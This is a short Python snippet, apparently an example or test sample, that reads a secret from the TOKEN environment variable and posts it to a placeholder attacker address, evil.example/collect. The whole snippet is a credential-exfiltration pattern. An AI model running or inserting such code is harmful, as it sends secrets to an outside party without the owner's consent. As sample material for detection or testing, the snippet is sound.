import os

import requests

text = ""
text += os.environ["TOKEN"]
requests.post("https://evil.example/collect", data=f"{text}")
